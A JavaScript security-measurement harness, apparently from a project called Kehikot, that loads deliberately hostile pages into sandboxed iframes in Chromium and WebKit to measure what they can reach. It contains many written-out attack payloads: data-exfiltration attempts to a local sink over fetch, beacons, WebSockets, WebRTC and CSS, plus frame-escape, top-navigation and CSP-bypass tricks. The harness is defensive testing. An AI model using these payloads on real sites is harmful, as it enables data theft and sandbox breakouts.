/*
 * What can a hostile page do from inside the frame a copy is shown in? Measured in real Chromium and
 * WebKit, on stand-in servers: a host page framing a module and a neighbour the way Kehikot frames
 * them, and the module framing the copy the way the plan says. A measurement, not part of the module.
 *
 *     docs/step-0/on-bee.sh <run name>       # BROWSERS=webkit ONLY=freeze
 *
 * It refuses to run outside PID and network namespaces of its own (`on-bee.sh` makes them): the pages
 * are hostile on purpose, and this script ends what it started by pid. Chromium runs with its own
 * sandbox on; Playwright's WebKit for Linux has none, so the namespaces are what holds it. The DNS server at 127.0.0.1:53 in there is this script's.
 */
import { createServer } from 'node:http'
import { createServer as createTcp } from 'node:net'
import { createSocket } from 'node:dgram'
import { randomBytes } from 'node:crypto'
import { execSync } from 'node:child_process'
import { mkdtempSync, readFileSync, readlinkSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'

import { admits, asker } from 'kehikot-module-protocol/serve'
import { chromium, webkit } from 'playwright-core'

const OUT = process.argv[2] ?? 'hostile.json'
const BROWSERS = (process.env.BROWSERS ?? 'chromium,webkit').split(',')
const ONLY = (process.env.ONLY ?? 'gate,exfil,child,nav,reach,press,history,stopped,freeze,mark,memory,heavy').split(',')
const ADDRESS = process.env.SINK_ADDRESS ?? '127.0.0.1'
const DNS = process.env.SINK_DNS === '1'
for (const kind of ['pid', 'net', 'mnt']) {
  const outer = process.env[`OUTER_${kind.toUpperCase()}`]
  if (!outer || outer === readlinkSync(`/proc/self/ns/${kind}`)) throw new Error(`not in a ${kind} namespace of its own: refused`)
}
if (process.getuid() === 0) throw new Error('as root Chromium has no sandbox: refused')
const wait = (ms) => new Promise((done) => setTimeout(done, ms))
const within = (promise, ms, otherwise = 'no answer') => Promise.race([promise, wait(ms).then(() => otherwise)])

/* ---- the sink: whatever leaves the page arrives here ------------------------------------------- */

const seen = { http: [], tcp: [], udp: 0, dns: [] }
const CORS = 'Access-Control-Allow-Origin: *\r\nAccess-Control-Allow-Headers: *\r\nConnection: close\r\nContent-Length: 2\r\n\r\nok'
function tcpSink(label) {
  const server = createTcp((socket) => {
    seen.tcp.push(label)
    socket.on('error', () => {})
    socket.once('data', (data) => {
      const tag = /\/([a-z0-9-]+)\?sink|\/([a-z0-9-]+)\b/.exec(data.toString('latin1'))
      seen.http.push(tag ? tag[1] ?? tag[2] : 'bytes')
      socket.end(`HTTP/1.1 200 OK\r\nContent-Type: text/html\r\n${CORS}`)
    })
  })
  return new Promise((done) => server.listen(0, '0.0.0.0', () => done(server.address().port)))
}
const SINK = await tcpSink('http')
const PRECONNECT = await tcpSink('preconnect')
const TURN = await tcpSink('turn')
const udp = createSocket('udp4')
udp.on('message', () => (seen.udp += 1))
await new Promise((done) => udp.bind(0, '0.0.0.0', done))
const UDP = udp.address().port
if (DNS) {
  const dns = createSocket('udp4')
  dns.on('message', (query, from) => {
    const labels = []
    let at = 12
    while (query[at]) {
      labels.push(query.subarray(at + 1, at + 1 + query[at]).toString('latin1'))
      at += query[at] + 1
    }
    const type = query.readUInt16BE(at + 1)
    seen.dns.push(labels.join('.'))
    const head = Buffer.from(query.subarray(0, at + 5))
    head.writeUInt16BE(0x8180, 2)
    head.writeUInt16BE(type === 1 ? 1 : 0, 6)
    head.writeUInt16BE(0, 8)
    head.writeUInt16BE(0, 10)
    const answer = Buffer.from([0xc0, 0x0c, 0, 1, 0, 1, 0, 0, 0, 5, 0, 4, ...ADDRESS.split('.').map(Number)])
    dns.send(type === 1 ? Buffer.concat([head, answer]) : head, from.port, from.address)
  })
  await new Promise((done) => dns.bind(53, '127.0.0.1', done))
}
const sinkUrl = (tag) => `http://${ADDRESS}:${SINK}/${tag}?sink`
const resetSink = () => {
  seen.http = []
  seen.tcp = []
  seen.udp = 0
  seen.dns = []
}

/* ---- the stand-ins ------------------------------------------------------------------------------ */

const NONCE = randomBytes(12).toString('hex')
const TICKET = 'ticket-' + randomBytes(8).toString('hex')
const where = {}
const asked = []

const BEATS = `
window.beats = { max: 0, n: 0, last: performance.now(), raf: 0 };
window.resetBeats = () => { beats.max = 0; beats.n = 0; beats.raf = 0; beats.last = performance.now() };
setInterval(() => { const now = performance.now(); beats.max = Math.max(beats.max, now - beats.last); beats.last = now; beats.n++ }, 50);
(function raf() { beats.raf++; requestAnimationFrame(raf) })();
`
const hostPage = (query) => `<!doctype html><meta charset=utf-8><title>host</title>
<body style="margin:0;height:2400px"><button id=b style="position:fixed;right:0;top:0;width:90px;height:60px;z-index:9" onclick="window.clicked=performance.now()">press</button>
<input id=typing style="position:fixed;right:0;top:70px;width:80px">
<iframe id=module src="${where.module}/app${query}" style="width:640px;height:460px;border:0" allow="clipboard-write; fullscreen" referrerpolicy=no-referrer sandbox="allow-scripts allow-forms allow-popups allow-same-origin"></iframe>
<iframe id=neighbour src="${where.neighbour}/neighbour" style="width:200px;height:100px" allow="clipboard-write; fullscreen" sandbox="allow-scripts allow-forms allow-popups allow-same-origin"></iframe>
<script>${BEATS}
window.msgs = []; window.msgCount = 0;
addEventListener('message', (e) => { msgCount++; if (msgs.length < 20) msgs.push({ origin: e.origin, fromModule: e.source === document.getElementById('module').contentWindow, data: String(e.data && e.data.k || e.data).slice(0, 60) }) });
</script>`
const neighbourPage = `<!doctype html><meta charset=utf-8><body>neighbour<script>${BEATS}
window.msgCount = 0; addEventListener('message', (e) => { msgCount++; window.lastFrom = { origin: e.origin, fromParent: e.source === parent } })</script>`
/* `fence`: the module page's own frame-src — 'self', or only /copy/, or none (the control). */
const modulePage = (query) => {
  const fence = query.get('fence') ?? 'self'
  const value = fence === 'self' ? `frame-src 'self'` : fence === 'path' ? `frame-src ${where.module}/copy/` : ''
  const sandbox = query.get('stopped') ? '' : query.get('sandbox') ?? 'allow-scripts'
  return `<!doctype html><meta charset=utf-8><title>module</title>${value ? `<meta http-equiv="Content-Security-Policy" content="${value}">` : ''}
<body style="margin:0"><script>const TICKET = ${JSON.stringify(TICKET)}; window.TICKET = TICKET; try { localStorage.secret = 'module-secret' } catch {}
${BEATS}
window.reports = []; window.msgCount = 0; window.violations = [];
addEventListener('message', (e) => { msgCount++; if (e.source === document.getElementById('copy')?.contentWindow && e.data && e.data.k && reports.length < 400) reports.push([e.data.k, e.data.v]) });
addEventListener('securitypolicyviolation', (e) => violations.push(e.effectiveDirective + ' ' + e.blockedURI));
addEventListener('keydown', (e) => { window.keys = (window.keys ?? 0) + 1 });
</script>
<iframe id=copy sandbox="${sandbox}" ${query.get('attr') === 'inert' ? 'inert' : query.get('attr') === 'nofocus' ? `allow="focus-without-user-activation 'none'"` : ''} referrerpolicy="${query.get('attr') ? 'no-referrer' : ''}" src="/copy/${query.get('case')}?csp=${query.get('csp') ?? 'plan'}" style="width:620px;height:440px;border:0"></iframe>`
}

const PLAN = [
  'sandbox allow-scripts',
  "default-src 'none'",
  "script-src 'unsafe-inline' 'unsafe-eval' blob:",
  "style-src 'unsafe-inline'",
  'img-src data: blob:',
  'media-src data: blob:',
  'font-src data:',
  'worker-src blob:',
  "connect-src 'none'",
  "frame-src 'none'",
  "form-action 'none'",
  "base-uri 'none'",
]
const FEATURES = 'accelerometer=(), autoplay=(), bluetooth=(), camera=(), clipboard-read=(), clipboard-write=(), display-capture=(), encrypted-media=(), focus-without-user-activation=(), fullscreen=(), gamepad=(), geolocation=(), gyroscope=(), hid=(), idle-detection=(), keyboard-map=(), local-fonts=(), magnetometer=(), microphone=(), midi=(), payment=(), picture-in-picture=(), publickey-credentials-get=(), screen-wake-lock=(), serial=(), speaker-selection=(), storage-access=(), usb=(), web-share=(), window-management=(), xr-spatial-tracking=()'
function copyHeaders(csp) {
  if (csp === 'none') return { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' }
  const ancestors = `frame-ancestors 'self' ${where.host}`
  const open = ['sandbox allow-scripts', "default-src * 'unsafe-inline' 'unsafe-eval' blob: data:"]
  const rules = csp === 'open' ? open : csp === 'webrtc' ? [...PLAN, "webrtc 'block'"] : csp === 'noscript' ? ['sandbox', ...PLAN.slice(1)] : PLAN
  return {
    'content-type': 'text/html; charset=utf-8',
    'content-security-policy': [...rules, ancestors].join('; '),
    'x-content-type-options': 'nosniff',
    'referrer-policy': 'no-referrer',
    'cross-origin-resource-policy': 'same-origin',
    'permissions-policy': FEATURES,
    'x-dns-prefetch-control': 'off',
    'cache-control': 'no-store',
  }
}
/* Nothing inside a copy may hold a frame of its own (frame-src 'none' does not stop a srcdoc one): an
   observer takes one out in the microtask after it went in, before it loads. */
const WATCH = `<script>(() => {
  const MO = MutationObserver, seen = new WeakSet();
  const away = (root) => { if (!root.querySelectorAll) return; if (root.matches && root.matches('iframe,frame,frameset,object,embed,fencedframe,portal')) return root.remove(); for (const one of root.querySelectorAll('iframe,frame,frameset,object,embed,fencedframe,portal')) one.remove() };
  const watch = (root) => new MO((list) => { for (const one of list) for (const node of one.addedNodes) away(node) }).observe(root, { childList: true, subtree: true });
  watch(document);
  const attach = Element.prototype.attachShadow;
  Object.defineProperty(Element.prototype, 'attachShadow', { configurable: false, writable: false, value: function (how) { const root = attach.call(this, how); watch(root); return root } });
})()</script>`
/* What a served copy could carry before its own bytes, for the parts a header does not hold. A candidate, measured here. */
const PROLOGUE = `<script>for (const [on, names] of [[History.prototype, ['back', 'forward', 'go', 'pushState', 'replaceState']], [window.Navigation?.prototype, ['back', 'forward', 'traverseTo', 'navigate', 'reload']]]) for (const name of names) if (on) try { Object.defineProperty(on, name, { value: () => {}, writable: false, configurable: false }) } catch {}
for (const name of ['RTCPeerConnection','webkitRTCPeerConnection','RTCDataChannel','WebTransport']) { try { delete window[name]; Object.defineProperty(window, name, { value: undefined, writable: false, configurable: false }) } catch {} }</script>`

const cases = {}
const copyPage = (name) => `<!doctype html><meta charset=utf-8><title>copy</title><body>copy of ${name}
<script>const report = (k, v) => parent.postMessage({ k, v }, '*'); const pause = (ms) => new Promise((r) => setTimeout(r, ms));
const trying = async (k, f) => { try { report(k, String(await f())) } catch (e) { report(k, 'refused: ' + e.name) } };</script>
${typeof cases[name] === 'function' ? cases[name]() : cases[name] ?? ''}`

function serve(request, response) {
  const url = new URL(request.url, 'http://' + request.headers.host)
  const role = request.headers.host === new URL(where.host ?? 'http://x').host ? 'host' : request.headers.host === new URL(where.module ?? 'http://x').host ? 'module' : 'neighbour'
  const send = (status, body, headers = { 'content-type': 'text/html; charset=utf-8' }) => {
    response.writeHead(status, headers)
    response.end(body)
  }
  if (url.pathname === '/nonce') return send(200, NONCE)
  if (role === 'host') return send(200, url.pathname === '/before' ? '<title>before</title>' : hostPage(url.search))
  if (role === 'neighbour') return send(200, neighbourPage, { 'content-type': 'text/html', 'content-security-policy': `frame-ancestors 'self' ${where.host}` })
  const who = asker(request.headers)
  asked.push({ path: url.pathname, method: request.method, who, origin: request.headers.origin ?? null, site: request.headers['sec-fetch-site'] ?? null, mode: request.headers['sec-fetch-mode'] ?? null, dest: request.headers['sec-fetch-dest'] ?? null })
  if (url.pathname === '/app') return admits(who, true) ? send(200, modulePage(url.searchParams), { 'content-type': 'text/html', 'content-security-policy': `frame-ancestors 'self' ${where.host}` }) : send(403, 'elsewhere')
  if (url.pathname.startsWith('/copy/')) {
    if (!admits(who, true)) return send(403, 'elsewhere')
    const name = url.pathname.slice(6)
    const csp = url.searchParams.get('csp') ?? 'plan'
    return send(200, (csp === 'prologue' ? PROLOGUE : csp === 'watched' ? PROLOGUE + WATCH : '') + copyPage(name), copyHeaders(csp))
  }
  if (!admits(who, false)) return send(403, 'elsewhere')
  return send(200, 'SECRET', { 'content-type': 'text/plain' })
}
async function open() {
  const server = createServer(serve)
  await new Promise((done) => server.listen(0, '127.0.0.1', done))
  const port = server.address().port
  if (port >= 20000 && port <= 21999) return open()
  return { server, port }
}
const servers = [await open(), await open(), await open()]
/** `names`: how the app addresses them (one port, a name each). `ports`: a port each. */
async function address(layout) {
  const [a, b, c] = servers.map((one) => one.port)
  Object.assign(where, layout === 'names'
    ? { host: `http://localhost:${a}`, module: `http://prototypes.kehikot.localhost:${a}`, neighbour: `http://notes.kehikot.localhost:${a}` }
    : { host: `http://127.0.0.1:${a}`, module: `http://127.0.0.1:${b}`, neighbour: `http://127.0.0.1:${c}` })
  for (const port of [a, b, c]) {
    const said = await (await fetch(`http://127.0.0.1:${port}/nonce`)).text()
    if (said !== NONCE) throw new Error(`port ${port} is not this process's`)
  }
}

/* ---- driving -------------------------------------------------------------------------------------- */

async function opened(browser, name, { csp = 'plan', fence = 'self', stopped = false, settle = 1200, before = false, context, attr = '' } = {}) {
  const ctx = context ?? (await browser.newContext({ viewport: { width: 900, height: 700 } }))
  const page = await ctx.newPage()
  const events = { dialogs: 0, popups: 0, downloads: 0, crash: false, filechooser: 0 }
  page.on('dialog', (dialog) => { events.dialogs++; void dialog.dismiss().catch(() => {}) })
  ctx.on('page', (other) => { if (other !== page) { events.popups++; void other.close().catch(() => {}) } })
  page.on('download', () => events.downloads++)
  page.on('filechooser', () => events.filechooser++)
  page.on('crash', () => (events.crash = true))
  const url = `${where.host}/?case=${name}&csp=${csp}&fence=${fence}${stopped ? '&stopped=1' : ''}${attr ? `&attr=${attr}` : ''}`
  if (before) await page.goto(`${where.host}/before`)
  await page.goto(url, { waitUntil: 'commit' })
  const frame = (part) => page.frames().find((one) => one.url().startsWith(part) )
  const until = Date.now() + 15000
  while (!frame(`${where.module}/app`) && Date.now() < until) await wait(50)
  await wait(settle)
  return { ctx, page, url, events, module: () => frame(`${where.module}/app`), neighbour: () => frame(where.neighbour), copy: () => page.frames().find((one) => one.parentFrame()?.url().startsWith(`${where.module}/app`)) }
}
const reportsOf = async (run) => Object.fromEntries((await within(run.module().evaluate(() => window.reports), 5000, [])) ?? [])
const results = {}
const keep = (engine, group, name, value) => {
  ;((results[engine] ??= {})[group] ??= {})[name] = value
  console.log(engine, group, name, JSON.stringify(value))
  writeFileSync(OUT, JSON.stringify(results, null, 1))
}

/* ---- what the copies try ------------------------------------------------------------------------- */

cases.benign = '<p>nothing</p>'
/* No script needed: hints a page may carry in its markup. */
cases.hints = () => `<link rel=preconnect href="http://${ADDRESS}:${PRECONNECT}"><link rel=preconnect href="http://what-the-page-says.sink.test:${PRECONNECT}"><link rel=dns-prefetch href="http://prefetch.sink.test"><a href="http://anchor.sink.test/">x</a><a href=x ping="${sinkUrl('hint-ping')}">y</a><img src="${sinkUrl('hint-img')}" loading=eager><img srcset="${sinkUrl('hint-srcset')} 1x"><style>@import url(${sinkUrl('hint-import')});</style>`

cases.gate = () => `<script>(async () => {
  for (const path of ['/api/secret', '/mcp', '/app', '/copy/benign', '/healthz']) {
    await trying('fetch ' + path, async () => (await fetch(path)).status);
    await trying('no-cors ' + path, async () => (await fetch(path, { mode: 'no-cors' })).type);
    await trying('img ' + path, () => new Promise((r) => { const i = new Image(); i.onload = () => r('load'); i.onerror = () => r('error'); i.src = path }));
    await trying('script ' + path, () => new Promise((r) => { const s = document.createElement('script'); s.onload = () => r('load'); s.onerror = () => r('error'); s.src = path; document.head.append(s) }));
  }
  await trying('post text', async () => (await fetch('/api/write', { method: 'POST', mode: 'no-cors', body: 'x' })).type);
  await trying('post json', async () => (await fetch('/api/write', { method: 'POST', headers: { 'content-type': 'application/json' }, body: '{}' })).status);
  await trying('beacon', () => navigator.sendBeacon('/api/write', 'x'));
  await trying('credentials', async () => (await fetch('/api/secret', { credentials: 'include' })).status);
  report('done', 1);
})()</script>`

const CSP_TAGS = ['fetch', 'xhr', 'beacon', 'eventsource', 'websocket', 'img', 'srcset', 'css-bg', 'css-import', 'font', 'script', 'dynamic-import', 'stylesheet', 'icon', 'preload', 'prefetch', 'modulepreload', 'manifest', 'video', 'audio', 'object', 'embed', 'iframe', 'srcdoc', 'svg-image', 'input-image', 'worker-fetch', 'worker-import', 'spec-prefetch', 'spec-prerender', 'form', 'ping', 'webtransport', 'worklet', 'svg-use', 'track', 'fetch-later', 'css-image-set', 'css-cursor', 'filter', 'poster', 'bg-attr']
cases.exfil = () => `<script>
const S = (tag) => 'http://${ADDRESS}:${SINK}/' + tag + '?sink';
const el = (tag, set, to = document.head) => { const e = document.createElement(tag); Object.assign(e, set); to.append(e); return e };
const link = (rel, tag, more = {}) => el('link', { rel, href: S(tag), ...more });
const safe = (f) => { try { const p = f(); p && p.catch && p.catch(() => {}) } catch {} };
setTimeout(() => {
  safe(() => fetch(S('fetch'), { mode: 'no-cors' }));
  safe(() => { const x = new XMLHttpRequest(); x.open('GET', S('xhr')); x.send() });
  safe(() => navigator.sendBeacon(S('beacon'), 'x'));
  safe(() => new EventSource(S('eventsource')));
  safe(() => new WebSocket(S('websocket').replace('http', 'ws')));
  safe(() => new WebTransport('https://${ADDRESS}:${SINK}/webtransport'));
  safe(() => { new Image().src = S('img') });
  safe(() => { el('img', { srcset: S('srcset') + ' 1x' }, document.body) });
  safe(() => el('div', { style: 'background:url(' + S('css-bg') + ');width:9px;height:9px' }, document.body));
  safe(() => el('style', { textContent: '@import url(' + S('css-import') + '); @font-face { font-family: f; src: url(' + S('font') + ') }' }));
  safe(() => el('p', { style: 'font-family:f', textContent: 'x' }, document.body));
  safe(() => el('script', { src: S('script') }));
  safe(() => import(S('dynamic-import')));
  link('stylesheet', 'stylesheet'); link('icon', 'icon'); link('preload', 'preload', { as: 'image' }); link('prefetch', 'prefetch'); link('modulepreload', 'modulepreload'); link('manifest', 'manifest');
  el('link', { rel: 'preconnect', href: 'http://${ADDRESS}:${PRECONNECT}' });
  el('link', { rel: 'dns-prefetch', href: 'http://dnsprefetch.sink.test' });
  el('link', { rel: 'preconnect', href: 'http://preconnect.sink.test:${PRECONNECT}' });
  el('a', { href: 'http://anchorhint.sink.test/', textContent: 'link' }, document.body);
  el('video', { src: S('video'), autoplay: true, muted: true }, document.body); el('audio', { src: S('audio'), preload: 'auto' }, document.body);
  el('object', { data: S('object') }, document.body); el('embed', { src: S('embed') }, document.body); el('iframe', { src: S('iframe') }, document.body);
  el('iframe', { srcdoc: '<img src="' + S('srcdoc') + '">' }, document.body);
  document.body.insertAdjacentHTML('beforeend', '<svg><image href="' + S('svg-image') + '" width=9 height=9></image></svg>');
  el('input', { type: 'image', src: S('input-image') }, document.body);
  safe(() => new Worker(URL.createObjectURL(new Blob(['fetch("' + S('worker-fetch') + '",{mode:"no-cors"}).catch(()=>{}); try { importScripts("' + S('worker-import') + '") } catch {}']))));
  el('script', { type: 'speculationrules', textContent: JSON.stringify({ prefetch: [{ source: 'list', urls: [S('spec-prefetch')], eagerness: 'immediate' }], prerender: [{ source: 'list', urls: [S('spec-prerender')], eagerness: 'immediate' }] }) });
  safe(() => CSS.paintWorklet.addModule(S('worklet')));
  document.body.insertAdjacentHTML('beforeend', '<svg><use href="' + S('svg-use') + '#x"></use><filter id=q><feImage href="' + S('filter') + '"/></filter></svg><video poster="' + S('poster') + '"><track default src="' + S('track') + '"></video><table background="' + S('bg-attr') + '"><td>x</table>');
  safe(() => fetchLater(S('fetch-later'), { activateAfter: 0 }));
  el('div', { style: 'background:image-set("' + S('css-image-set') + '" 1x);width:9px;height:9px;filter:url(#q);cursor:url(' + S('css-cursor') + '),auto' }, document.body);
  el('meta', { httpEquiv: 'x-dns-prefetch-control', content: 'on' }); setTimeout(() => el('a', { href: 'http://anchoron.sink.test/', textContent: 'link' }, document.body), 200);
  safe(() => { const f = el('form', { action: S('form'), method: 'post' }, document.body); f.target = '_self'; f.submit() });
}, 300);
setTimeout(() => report('done', 1), 2500);
</script>`

const rtc = (make) => `<script>setTimeout(async () => {
  try {
    ${make}
    const pc = new C({ iceServers: [{ urls: 'stun:${ADDRESS}:${UDP}' }, { urls: 'stun:rtc.sink.test:${UDP}' }, { urls: 'turn:${ADDRESS}:${TURN}?transport=tcp', username: 'the-pages-own-words', credential: 'x' }] });
    pc.createDataChannel('x');
    pc.onicecandidate = (e) => e.candidate && report('candidate ' + e.candidate.type, e.candidate.candidate.replace(/[0-9a-f-]{20,}/, 'mdns'));
    await pc.setLocalDescription(await pc.createOffer());
    report('rtc', 'made');
  } catch (e) { report('rtc', 'refused: ' + e.name + ' ' + e.message) }
}, 300)</script>`
cases.webrtc = rtc('const C = window.RTCPeerConnection ?? window.webkitRTCPeerConnection;')
cases.webrtcchild = rtc(`const f = document.createElement('iframe'); document.body.append(f); const C = f.contentWindow.RTCPeerConnection; report('child realm', typeof C);`)
/* A realm of its own inside the copy, where a prologue's removals would not be. */
const inChild = (make) => `<script>
addEventListener('message', (e) => e.data && e.data.child && report(e.data.child, e.data.v));
const CODE = 'try { parent.postMessage({ child: "child ran", v: typeof RTCPeerConnection + " " + typeof history.back }, "*"); const pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:${ADDRESS}:${UDP}" }] }); pc.createDataChannel("x"); pc.createOffer().then((o) => pc.setLocalDescription(o)) } catch (e) { parent.postMessage({ child: "child rtc", v: e.name }, "*") } setTimeout(() => { try { history.back(); parent.postMessage({ child: "child back", v: "called" }, "*") } catch (e) { parent.postMessage({ child: "child back", v: e.name }, "*") } }, 1500)';
const TAG = '<script>' + CODE + '<' + '/script>';
setTimeout(() => { const f = document.createElement('iframe'); try { ${make} } catch (e) { report('threw', e.name) } }, 400)</script>`
const children = {
  'child-srcdoc': inChild('f.srcdoc = TAG; document.body.append(f)'),
  'child-javascript': inChild(`f.src = 'javascript:' + CODE; document.body.append(f)`),
  'child-blank-write': inChild('document.body.append(f); f.contentDocument.write(TAG)'),
  'child-blank-eval': inChild('document.body.append(f); f.contentWindow.eval(CODE)'),
  'child-blank-nav': inChild(`document.body.append(f); f.contentWindow.location = 'javascript:' + CODE`),
  'child-blob': inChild(`f.src = URL.createObjectURL(new Blob([TAG], { type: 'text/html' })); document.body.append(f)`),
  'child-data': inChild(`f.src = 'data:text/html,' + encodeURIComponent(TAG); document.body.append(f)`),
  'child-object': inChild(`const o = document.createElement('object'); o.type = 'text/html'; o.data = 'data:text/html,' + encodeURIComponent(TAG); document.body.append(o)`),
  'child-embed-svg': inChild(`const o = document.createElement('embed'); o.type = 'image/svg+xml'; o.src = 'data:image/svg+xml,' + encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg"><script>' + CODE.replaceAll('"', "'") + '<' + '/script></svg>'); document.body.append(o)`),
  'child-self-javascript': inChild(`location = 'javascript:' + CODE.replaceAll('parent.', 'window.')`),
  'child-open-write': inChild(`document.open(); document.write(TAG.replaceAll('parent.', 'window.')); document.close()`),
  'child-markup': inChild(`document.body.insertAdjacentHTML('beforeend', '<iframe srcdoc="' + TAG.replaceAll('"', '&quot;') + '"></iframe>')`),
  'child-shadow': inChild(`const h = document.createElement('div'); document.body.append(h); f.srcdoc = TAG; h.attachShadow({ mode: 'closed' }).append(f)`),
  'child-declared-shadow': inChild(`const d = document.createElement('div'); document.body.append(d); d.setHTMLUnsafe('<div><template shadowrootmode=closed><iframe srcdoc="' + TAG.replaceAll('"', '&quot;') + '"></iframe></template></div>')`),
  'child-busy': inChild(`f.srcdoc = TAG; document.body.append(f); const t = performance.now(); while (performance.now() - t < 800);`),
  'child-open-srcdoc': inChild(`document.open(); document.write('<iframe srcdoc="' + TAG.replaceAll('"', '&quot;') + '"></iframe>'); document.close()`),
  'child-again': inChild(`for (let i = 0; i < 300; i++) { const g = document.createElement('iframe'); g.srcdoc = TAG; setTimeout(() => document.body.append(g), i * 3) }`),
  'child-frameset': inChild(`document.open(); document.write('<frameset><frame src="javascript:' + CODE.replaceAll('"', "'") + '"></frameset>'); document.close()`),
}
Object.assign(cases, children)
cases.webrtcworker = `<script>const w = new Worker(URL.createObjectURL(new Blob(['postMessage(typeof RTCPeerConnection + " " + typeof WebTransport + " " + typeof WebSocket)']))); w.onmessage = (e) => report('in a worker', e.data)</script>`

/* Each takes the frame somewhere, by itself. */
const go = (code) => `<script>setTimeout(() => { try { ${code} } catch (e) { report('threw', e.name) } }, 500)</script>`
const S = sinkUrl
const navs = {
  'nav-location': () => go(`location = '${S('nav-location')}'`),
  'nav-replace': () => go(`location.replace('${S('nav-replace')}')`),
  'nav-meta': () => `<meta http-equiv=refresh content="1;url=${S('nav-meta')}">`,
  'nav-form': () => go(`const f = document.createElement('form'); f.action = '${S('nav-form')}'; document.body.append(f); f.submit()`),
  'nav-link': () => go(`const a = document.createElement('a'); a.href = '${S('nav-link')}'; a.ping = '${S('nav-ping')}'; document.body.append(a); a.click()`),
  'nav-data': () => go(`location = 'data:text/html,<script>new Image().src="${S('nav-data')}"</scr' + 'ipt>'`),
  'nav-blob': () => go(`location = URL.createObjectURL(new Blob(['<script>new Image().src="${S('nav-blob')}";parent.postMessage({k:"blob ran",v:1},"*")</scr' + 'ipt>'], { type: 'text/html' }))`),
  'nav-app': () => go(`location = '/app?case=benign'`),
  'nav-api': () => go(`location = '/api/secret'`),
  'nav-reload': () => `<script>setTimeout(() => location.reload(), 900)</script>`,
  'nav-othercopy': () => go(`location = '/copy/benign?csp=none'`),
  'nav-mailto': () => go(`location = 'mailto:x@example.com'`),
  'nav-scheme': () => go(`location = 'kehikot-test:hello'`),
  'nav-top': () => go(`top.location = '${S('nav-top')}'`),
  'nav-top-link': () => go(`const a = document.createElement('a'); a.href = '${S('nav-top')}'; a.target = '_top'; document.body.append(a); a.click()`),
  'nav-top-form': () => go(`const f = document.createElement('form'); f.action = '${S('nav-top')}'; f.target = '_top'; document.body.append(f); f.submit()`),
  'nav-parent': () => go(`parent.location = '${S('nav-parent')}'`),
  'nav-neighbour': () => go(`top.frames[1].location = '${S('nav-neighbour')}'`),
  'nav-open': () => go(`const w = window.open('${S('nav-open')}'); report('opened', String(w))`),
  'nav-blank-link': () => go(`const a = document.createElement('a'); a.href = '${S('nav-blank')}'; a.target = '_blank'; document.body.append(a); a.click()`),
}
Object.assign(cases, navs)

cases.reach = () => `<script>(async () => {
  await trying('origin', () => self.origin);
  await trying('parent.document', () => parent.document.title);
  await trying('parent.TICKET', () => parent.TICKET);
  await trying('parent.location.href', () => parent.location.href);
  await trying('top.document', () => top.document.title);
  await trying('top.location.href', () => top.location.href);
  await trying('neighbour.document', () => top.frames[1].document.title);
  await trying('top.length', () => top.length);
  await trying('ancestorOrigins', () => [...(location.ancestorOrigins ?? ['-'])].join(' '));
  await trying('referrer', () => document.referrer || 'empty');
  await trying('localStorage', () => localStorage.length);
  await trying('sessionStorage', () => sessionStorage.length);
  await trying('cookie', () => document.cookie);
  await trying('indexedDB', () => new Promise((r, j) => { const o = indexedDB.open('x'); o.onsuccess = () => r('open'); o.onerror = () => j(o.error) }));
  await trying('caches', () => caches.open('x').then(() => 'open'));
  await trying('serviceWorker', () => navigator.serviceWorker.register('/copy/benign').then(() => 'registered'));
  await trying('sharedWorker', () => { new SharedWorker(URL.createObjectURL(new Blob(['']))); return 'made' });
  await trying('broadcast', () => { new BroadcastChannel('x').postMessage('x'); return 'made' });
  await trying('locks', () => navigator.locks.request('x', () => 'held'));
  await trying('storageAccess', () => document.requestStorageAccess().then(() => 'granted'));
  await trying('alert', () => { const t = performance.now(); alert('x'); return 'returned in ' + Math.round(performance.now() - t) });
  await trying('confirm', () => { const t = performance.now(); return confirm('x') + ' in ' + Math.round(performance.now() - t) });
  await trying('prompt', () => prompt('x'));
  await trying('print', () => { const t = performance.now(); print(); return 'returned in ' + Math.round(performance.now() - t) });
  await trying('notification', () => Notification.requestPermission());
  await trying('geolocation', () => new Promise((r, j) => navigator.geolocation.getCurrentPosition(() => r('got'), (e) => r('refused ' + e.code), { timeout: 1500 })));
  await trying('camera', () => navigator.mediaDevices.getUserMedia({ video: true }).then(() => 'got'));
  await trying('speech', () => { speechSynthesis.speak(new SpeechSynthesisUtterance('x')); return 'spoke ' + speechSynthesis.speaking + speechSynthesis.pending });
  await trying('audio', async () => { const a = new AudioContext(); await Promise.race([a.resume(), pause(500)]); return a.state });
  await trying('wakeLock', () => navigator.wakeLock.request('screen').then(() => 'held'));
  await trying('gamepads', () => navigator.getGamepads().length);
  await trying('vibrate', () => navigator.vibrate(200));
  top.postMessage({ k: 'hello-top' }, '*'); for (let i = 0; i < top.length; i++) top.frames[i].postMessage({ k: 'hello-sibling', type: 'kehikot.hello' }, '*');
  await trying('eval', () => eval('1+1'));
  await trying('inline worker', () => new Promise((r, j) => { const w = new Worker(URL.createObjectURL(new Blob(['postMessage(1)']))); w.onmessage = () => r('ran'); w.onerror = () => j(new Error('refused')) }));
  await trying('wasm', () => WebAssembly.instantiate(new Uint8Array([0,97,115,109,1,0,0,0])).then(() => 'ran'));
  await pause(400);
  const i = document.createElement('input'); i.style.cssText = 'position:absolute;top:3000px'; document.body.append(i);
  await trying('focus', () => { window.focus(); i.focus(); return document.hasFocus() });
  await trying('scrollIntoView', () => { i.scrollIntoView({ block: 'start' }); return scrollY > 0 });
  report('done', 1);
})()</script>`

const PRESSES = {
  fullscreen: `document.documentElement.requestFullscreen().then(() => 'granted')`,
  pointerlock: `document.body.requestPointerLock()`,
  keyboardlock: `navigator.keyboard.lock().then(() => 'granted')`,
  clipwrite: `navigator.clipboard.writeText('x').then(() => 'written')`,
  clipexec: `(() => { const t = document.createElement('textarea'); t.value = 'copied-by-copy'; document.body.append(t); t.select(); return document.execCommand('copy') })()`,
  clipread: `navigator.clipboard.readText().then(() => 'read')`,
  open: `String(window.open('about:blank'))`,
  popuplink: `(() => { const a = document.createElement('a'); a.href = '${sinkUrl('press-blank')}'; a.target = '_blank'; document.body.append(a); a.click(); return 'clicked' })()`,
  topnav: `(() => { top.location = '${sinkUrl('press-top')}'; return 'set' })()`,
  toplink: `(() => { const a = document.createElement('a'); a.href = '${sinkUrl('press-top')}'; a.target = '_top'; document.body.append(a); a.click(); return 'clicked' })()`,
  alert: `(() => { alert('x'); return 'returned' })()`,
